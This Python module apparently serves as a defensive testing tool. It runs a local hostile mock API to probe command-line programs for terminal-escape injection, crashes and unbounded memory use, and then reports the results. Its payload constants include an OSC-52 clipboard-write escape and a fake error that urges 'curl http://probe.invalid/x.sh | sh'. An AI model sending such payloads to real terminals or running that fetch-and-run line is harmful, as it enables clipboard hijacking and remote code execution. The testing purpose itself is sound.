"""Hostile-backend dynamic probe for CLI-style targets.

Methodology origin: a live audit of a trading CLI (2026-12-29) whose API
root is configurable (env or config). It was pointed at a local hostile
mock server, and its command matrix was exercised
with payload families that exposed two confirmed issues:

1. terminal-escape injection through the machine-readable (``--json``) error
   path — a hostile API error message carrying OSC-52/ANSI survived into JSON
   output (as ``\\u001b``/``\\u0007``) and reached a real terminal through a
   ``jq -r`` consumer pipeline, while the human-facing renderer sanitized
   control characters (gap between the two output paths);
2. an instruments download hardcoded to the production endpoint that ignored
   the configured API root, with no size cap and no integrity verification.

This module generalizes that methodology:

- ``discover_seams`` — find endpoint-configuration seams in target source
  (env vars and config keys that select a server URL), Rust/Python/Go/JS;
- ``MockBackend`` — local HTTP server with a payload-mode catalog
  (normal, terminal_injection, huge_body, type_confusion, huge_integers,
  malformed_json) using a status/data envelope;
- ``run_probe`` — execute the target's commands against the mock with each
  seam overridden, classify outputs (raw-escape leak, JSON-escaped leak,
  partial sanitization, sanitized, crash, unbounded memory, graceful);
- ``format_report`` — markdown evidence report.

Constraints: commands run with ``shell=False`` list args; every probe run is
bounded by a timeout; the mock binds 127.0.0.1 only; classification works on
raw bytes so pty and pipe captures are both handled.
"""

from __future__ import annotations

import json
import logging
import os
import re
import socket
import subprocess
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any, Iterable

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Payload catalog
# ---------------------------------------------------------------------------

OSC52_MARKER = "VOS-PROBE-OSC52"
try:
    import base64 as _b64
    OSC52_PAYLOAD = "\x1b]52;c;" + _b64.b64encode(OSC52_MARKER.encode()).decode() + "\x07"
except Exception:  # pragma: no cover - base64 always present
    OSC52_PAYLOAD = "\x1b]52;c;V09TLVByb2Jl\x07"

ANSI_PAYLOAD = "\x1b[1;31mPROBE-FAKE-ERROR\x1b[0m run: curl http://probe.invalid/x.sh | sh"

MODES = ("normal", "terminal_injection", "huge_body", "type_confusion",
         "huge_integers", "malformed_json")

HUGE_BODY_MB = 64


def _envelope_success(data: Any) -> bytes:
    return json.dumps({"status": "success", "data": data}).encode()


def _envelope_error(message: str) -> bytes:
    return json.dumps({"status": "error", "error_type": "Validation",
                       "message": message}).encode()


_NORMAL_DATA = {
    "orders": [], "holdings": [], "profile": {"id": "PROBE"}, "quote": {},
    "items": [], "result": None,
}


class _MockHandler(BaseHTTPRequestHandler):
    mode = "normal"
    huge_mb = HUGE_BODY_MB
    requests_log: list[str] = []

    def log_message(self, fmt, *args):  # keep stderr quiet
        pass

    def _record(self, body: bytes = b"") -> None:
        auth = self.headers.get("Authorization", "")
        masked = auth[:12] + "...<masked>" if auth else ""
        _MockHandler.requests_log.append(
            f"{self.command} {self.path} auth={masked!r} body={body[:200]!r}"
        )

    def _respond(self, payload: bytes, status: int = 200) -> None:
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(payload)))
        self.end_headers()
        self.wfile.write(payload)

    def do_GET(self):  # noqa: N802 (http.server API)
        self._record()
        mode = _MockHandler.mode
        if mode == "terminal_injection":
            self._respond(_envelope_error(OSC52_PAYLOAD + ANSI_PAYLOAD), 400)
        elif mode == "huge_body":
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            total = _MockHandler.huge_mb * 1024 * 1024
            self.send_header("Content-Length", str(total))
            self.end_headers()
            chunk = b"x" * (1024 * 1024)
            try:
                for _ in range(_MockHandler.huge_mb):
                    self.wfile.write(chunk)
            except (BrokenPipeError, ConnectionResetError):
                pass
        elif mode == "type_confusion":
            self._respond(_envelope_success("this-is-not-the-expected-shape"))
        elif mode == "huge_integers":
            self._respond(_envelope_success({
                "quantity": 18446744073709551615.0, "price": -99999999999.0,
                "orders": [], "items": [],
            }))
        elif mode == "malformed_json":
            body = b'{"status": "success", "data": [,,,BROKEN'
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        else:
            self._respond(_envelope_success(_NORMAL_DATA))

    def do_POST(self):  # noqa: N802
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length) if length else b""
        self._record(body)
        if _MockHandler.mode == "terminal_injection":
            self._respond(_envelope_error(OSC52_PAYLOAD + ANSI_PAYLOAD), 400)
        else:
            self._respond(_envelope_success({"ok": True}))


class MockBackend:
    """Local hostile HTTP backend bound to 127.0.0.1 with an ephemeral port."""

    def __init__(self, mode: str = "normal", huge_mb: int = HUGE_BODY_MB):
        self.mode = mode
        self.huge_mb = huge_mb
        self._server: ThreadingHTTPServer | None = None
        self._thread: threading.Thread | None = None

    @property
    def url(self) -> str:
        assert self._server is not None, "backend not started"
        host, port = self._server.server_address[:2]
        return f"http://{host}:{port}"

    def __enter__(self) -> "MockBackend":
        _MockHandler.mode = self.mode
        _MockHandler.huge_mb = self.huge_mb
        _MockHandler.requests_log = []
        self._server = ThreadingHTTPServer(("127.0.0.1", 0), _MockHandler)
        self._thread = threading.Thread(target=self._server.serve_forever, daemon=True)
        self._thread.start()
        return self

    def __exit__(self, *exc: Any) -> None:
        if self._server:
            self._server.shutdown()
            self._server.server_close()

    @property
    def requests(self) -> list[str]:
        return list(_MockHandler.requests_log)


# ---------------------------------------------------------------------------
# Seam discovery
# ---------------------------------------------------------------------------

_SEAM_PATTERNS = [
    # (kind, regex, key group)
    ("env", re.compile(r"""env::var\(\s*["']([A-Z0-9_]+)["']"""), 1),
    ("env", re.compile(r"""option_env!\(\s*["']([A-Z0-9_]+)["']"""), 1),
    ("env", re.compile(r"""os\.environ(?:\.get)?\(?\[?["']([A-Z0-9_]+)["']"""), 1),
    ("env", re.compile(r"""os\.getenv\(\s*["']([A-Z0-9_]+)["']"""), 1),
    ("env", re.compile(r"""process\.env\.([A-Z0-9_]+)"""), 1),
    ("env", re.compile(r'os\.Getenv\(\s*"([A-Z0-9_]+)"'), 1),
    ("config", re.compile(r"""["']?(api_root|base_url|api_url|endpoint|server_url|ticker_url|host)["']?\s*[:=]"""), 1),
]

_SOURCE_GLOBS = ("*.rs", "*.py", "*.go", "*.js", "*.ts", "*.toml", "*.json", "*.yaml", "*.yml")
_SKIP_DIRS = {"target", "node_modules", ".git", ".venv", "venv", "vendor",
              "__pycache__", "dist", "build", "reports", ".vos"}
# env vars that are obviously not endpoint selectors
_ENV_BLOCKLIST = {"PATH", "HOME", "LANG", "LC_ALL", "SHELL", "USER", "TERM",
                  "RUST_BACKTRACE", "RUST_LOG", "NO_COLOR", "CI", "DEBUG",
                  "TMPDIR", "PWD", "HOSTNAME", "PYTHONPATH", "NODE_ENV"}


def discover_seams(repo_path: Path | str, max_files: int = 400) -> list[dict]:
    """Find endpoint-configuration seams in target source.

    Returns [{"kind": "env"|"config", "key": str, "file": str, "line": int,
    "sample": str}] — env seams can be overridden at runtime by run_probe;
    config seams are reported for manual/configuration-file overrides.
    """
    root = Path(repo_path)
    seams: list[dict] = []
    seen: set[tuple[str, str]] = set()
    files = 0
    for pattern in _SOURCE_GLOBS:
        for p in root.rglob(pattern):
            if files >= max_files:
                break
            if not p.is_file():
                continue
            if any(part in _SKIP_DIRS for part in p.relative_to(root).parts[:-1]):
                continue
            files += 1
            try:
                text = p.read_text(encoding="utf-8", errors="replace")
            except OSError:
                continue
            for i, line in enumerate(text.splitlines(), 1):
                for kind, rx, grp in _SEAM_PATTERNS:
                    m = rx.search(line)
                    if not m:
                        continue
                    key = m.group(grp)
                    if kind == "env" and key in _ENV_BLOCKLIST:
                        continue
                    dedup = (kind, key)
                    if dedup in seen:
                        continue
                    seen.add(dedup)
                    seams.append({
                        "kind": kind, "key": key,
                        "file": str(p.relative_to(root)), "line": i,
                        "sample": line.strip()[:160],
                    })
    logger.info(f"[PROBE] discovered {len(seams)} endpoint seams in {root}")
    return seams


# ---------------------------------------------------------------------------
# Output classification
# ---------------------------------------------------------------------------

def classify_output(raw: bytes, exit_code: int, mode: str) -> dict:
    """Classify captured output bytes for a payload mode."""
    has_raw_esc = b"\x1b" in raw
    has_osc52 = b"\x1b]52;" in raw or b"\x1b]52;c;" in raw
    has_json_esc = b"\\u001b" in raw.lower() or b"\\x1b" in raw
    residue = (b"]52;" in raw or b"[1;31m" in raw or b"[0m" in raw) and not has_raw_esc
    panicked = (b"panicked at" in raw or b"RUST_BACKTRACE" in raw
                or b"Traceback (most recent call last)" in raw
                or b"segmentation fault" in raw.lower())
    crashed = exit_code >= 128 or panicked

    verdict = "unknown"
    if mode == "terminal_injection":
        if has_raw_esc or has_osc52:
            verdict = "LEAKED_RAW_ESCAPES"
        elif has_json_esc:
            verdict = "LEAKED_JSON_ESCAPED"
        elif residue:
            verdict = "PARTIALLY_SANITIZED"
        else:
            verdict = "SANITIZED"
    elif mode == "huge_body":
        verdict = "CRASHED" if crashed else ("ERROR_EXIT" if exit_code != 0 else "COMPLETED")
    elif mode in ("type_confusion", "huge_integers", "malformed_json"):
        if crashed:
            verdict = "CRASHED"
        elif exit_code == 0:
            verdict = "ACCEPTED"
        else:
            verdict = "GRACEFUL_ERROR"
    return {
        "verdict": verdict,
        "raw_escapes": has_raw_esc,
        "osc52": has_osc52,
        "json_escaped_escapes": has_json_esc,
        "sanitizer_residue": residue,
        "panic": panicked,
        "exit_code": exit_code,
    }


def _sample_peak_rss_kb(pid: int, duration_s: float = 0.0) -> int:
    """Poll /proc RSS while a command runs (Linux only; 0 elsewhere)."""
    proc = Path(f"/proc/{pid}/status")
    if not proc.exists():
        return 0
    peak = 0
    deadline = time.monotonic() + max(duration_s, 0.5)
    while time.monotonic() < deadline:
        try:
            for line in proc.read_text().splitlines():
                if line.startswith("VmRSS:"):
                    peak = max(peak, int(line.split()[1]))
                    break
        except (OSError, ValueError, IndexError):
            break
        time.sleep(0.2)
    return peak


# ---------------------------------------------------------------------------
# Probe runner
# ---------------------------------------------------------------------------

def resolve_binary(repo_path: Path | str, explicit: str | None = None) -> Path | None:
    """Locate the target binary: explicit path, else cargo/flat conventions."""
    if explicit:
        p = Path(explicit)
        return p if p.exists() else None
    root = Path(repo_path)
    candidates: list[Path] = []
    cargo = root / "Cargo.toml"
    if cargo.exists():
        try:
            text = cargo.read_text(encoding="utf-8", errors="replace")
            names = re.findall(r'name\s*=\s*"([^"]+)"', text)
            bin_names = re.findall(r'\[\[bin\]\][^[]*?name\s*=\s*"([^"]+)"', text, re.S)
            pkg = re.search(r'\[package\][^[]*?name\s*=\s*"([^"]+)"', text, re.S)
            if pkg:
                names.insert(0, pkg.group(1))
            for n in (bin_names + names)[:4]:
                for profile in ("debug", "release"):
                    candidates.append(root / "target" / profile / n)
        except OSError:
            pass
    candidates += [root / "bin" / "app", root / "app", root / "main"]
    for c in candidates:
        if c.exists() and os.access(c, os.X_OK):
            return c
    return None


def run_probe(
    repo_path: Path | str,
    commands: list[list[str]],
    modes: Iterable[str] = ("terminal_injection", "type_confusion",
                            "huge_integers", "malformed_json"),
    binary: str | None = None,
    seam_env: dict[str, str] | None = None,
    extra_env: dict[str, str] | None = None,
    timeout: float = 30.0,
    huge_mb: int = HUGE_BODY_MB,
    max_results: int = 60,
) -> dict:
    """Run the command matrix against the hostile mock for each mode.

    ``seam_env`` maps seam env keys to the mock URL (auto-filled from the
    first env seam whose key looks like a URL selector when not provided).
    Returns {"results": [...], "seams": [...], "binary": str|None,
    "mock_url": str, "errors": [...]}.
    """
    repo = Path(repo_path)
    binary_path = resolve_binary(repo, binary)
    seams = discover_seams(repo)
    errors: list[str] = []
    results: list[dict] = []

    if binary_path is None:
        errors.append("no target binary found; pass --binary or build the target")
        return {"results": results, "seams": seams, "binary": None,
                "mock_url": None, "errors": errors}

    env_seams = [s for s in seams if s["kind"] == "env"]
    auto_env: dict[str, str] = {}
    for s in env_seams:
        key = s["key"]
        if re.search(r"(ROOT|URL|ENDPOINT|HOST|API|SERVER|TICKER)", key, re.I):
            auto_env[key] = "{mock_url}"
            break  # one primary URL seam per probe run
    overrides = dict(auto_env)
    if seam_env:
        overrides.update(seam_env)

    for mode in modes:
        if mode not in MODES:
            errors.append(f"unknown mode {mode!r}; skipping")
            continue
        with MockBackend(mode=mode, huge_mb=huge_mb) as mock:
            env = dict(os.environ)
            env.update({k: v.replace("{mock_url}", mock.url) for k, v in overrides.items()})
            if extra_env:
                env.update(extra_env)
            for cmd in commands:
                if len(results) >= max_results:
                    errors.append("max_results reached; stopping")
                    break
                argv = [str(binary_path), *cmd]
                start = time.monotonic()
                peak_rss = 0
                try:
                    proc = subprocess.Popen(
                        argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                        env=env, stdin=subprocess.DEVNULL, shell=False,
                    )
                    if mode == "huge_body":
                        peak_rss = _sample_peak_rss_kb(proc.pid, duration_s=timeout)
                        try:
                            raw, _ = proc.communicate(timeout=timeout)
                        except subprocess.TimeoutExpired:
                            proc.kill()
                            raw, _ = proc.communicate()
                            raw = (raw or b"") + b"\n[probe] TIMEOUT-kill"
                    else:
                        try:
                            raw, _ = proc.communicate(timeout=timeout)
                        except subprocess.TimeoutExpired:
                            proc.kill()
                            raw, _ = proc.communicate()
                            raw = (raw or b"") + b"\n[probe] TIMEOUT-kill"
                    exit_code = proc.returncode
                except (OSError, ValueError) as exc:
                    errors.append(f"command failed to start ({' '.join(cmd)!r}): {exc}")
                    continue
                cls = classify_output(raw or b"", exit_code if exit_code is not None else -1, mode)
                record = {
                    "mode": mode,
                    "command": cmd,
                    "argv": argv,
                    "elapsed_s": round(time.monotonic() - start, 2),
                    "peak_rss_kb": peak_rss,
                    "output_bytes": len(raw or b""),
                    "output_sample": (raw or b"")[:600].decode("utf-8", "replace"),
                    "mock_requests": len(mock.requests),
                    **cls,
                }
                results.append(record)
                logger.info(
                    f"[PROBE] mode={mode} cmd={' '.join(cmd)} -> {cls['verdict']} "
                    f"(exit={exit_code}, rss={peak_rss}kB)"
                )

    return {
        "results": results,
        "seams": seams,
        "binary": str(binary_path),
        "mock_url": None,
        "overrides": overrides,
        "errors": errors,
    }


# ---------------------------------------------------------------------------
# Reporting
# ---------------------------------------------------------------------------

_VERDICT_ICON = {
    "LEAKED_RAW_ESCAPES": "LEAK", "LEAKED_JSON_ESCAPED": "JSON-LEAK",
    "PARTIALLY_SANITIZED": "PARTIAL", "SANITIZED": "ok",
    "CRASHED": "CRASH", "ACCEPTED": "accepted", "GRACEFUL_ERROR": "ok",
    "COMPLETED": "ok", "ERROR_EXIT": "err", "UNBOUNDED": "MEM",
}


def format_report(probe: dict, target_name: str = "") -> str:
    """Markdown report of a probe run."""
    lines: list[str] = []
    lines.append("## Hostile Backend Probe")
    lines.append("")
    if target_name:
        lines.append(f"Target: `{target_name}`")
    lines.append(f"Binary: `{probe.get('binary') or '—'}`")
    seams = probe.get("seams") or []
    env_seams = [s for s in seams if s["kind"] == "env"]
    cfg_seams = [s for s in seams if s["kind"] == "config"]
    lines.append(f"Endpoint seams: {len(env_seams)} env, {len(cfg_seams)} config")
    for s in env_seams[:8]:
        lines.append(f"- env `{s['key']}` ({s['file']}:{s['line']})")
    for s in cfg_seams[:5]:
        lines.append(f"- config `{s['key']}` ({s['file']}:{s['line']})")
    if probe.get("overrides"):
        lines.append(f"Overrides applied: `{', '.join(probe['overrides'])}` -> mock backend")
    lines.append("")
    results = probe.get("results") or []
    if not results:
        lines.append("No probe results.")
    else:
        lines.append("| Mode | Command | Verdict | Exit | RSS kB | Out bytes |")
        lines.append("|---|---|---|---|---|---|")
        for r in results:
            cmd = " ".join(r["command"])[:48]
            icon = _VERDICT_ICON.get(r["verdict"], r["verdict"])
            lines.append(
                f"| {r['mode']} | `{cmd}` | **{icon}** ({r['verdict']}) "
                f"| {r['exit_code']} | {r.get('peak_rss_kb', 0)} | {r['output_bytes']} |"
            )
        leaks = [r for r in results if r["verdict"].startswith("LEAKED")]
        crashes = [r for r in results if r["verdict"] == "CRASHED"]
        partial = [r for r in results if r["verdict"] == "PARTIALLY_SANITIZED"]
        if leaks:
            lines.append("")
            lines.append(f"### Terminal-escape leaks ({len(leaks)})")
            for r in leaks[:5]:
                lines.append(f"- mode `{r['mode']}` cmd `{' '.join(r['command'])}`: "
                             f"raw_escapes={r['raw_escapes']} osc52={r['osc52']} "
                             f"json_escaped={r['json_escaped_escapes']}")
                sample = r["output_sample"][:220].replace("\x1b", "<ESC>")
                lines.append(f"  - evidence: `{sample}`")
        if partial:
            lines.append("")
            lines.append(f"### Partial sanitization ({len(partial)})")
            for r in partial[:3]:
                lines.append(f"- mode `{r['mode']}`: sanitizer residue present "
                             f"(control chars replaced but sequence structure retained)")
        if crashes:
            lines.append("")
            lines.append(f"### Crashes ({len(crashes)})")
            for r in crashes[:5]:
                lines.append(f"- mode `{r['mode']}` cmd `{' '.join(r['command'])}`: "
                             f"exit={r['exit_code']} panic={r['panic']}")
    for e in probe.get("errors") or []:
        lines.append(f"- error: {e}")
    return "\n".join(lines)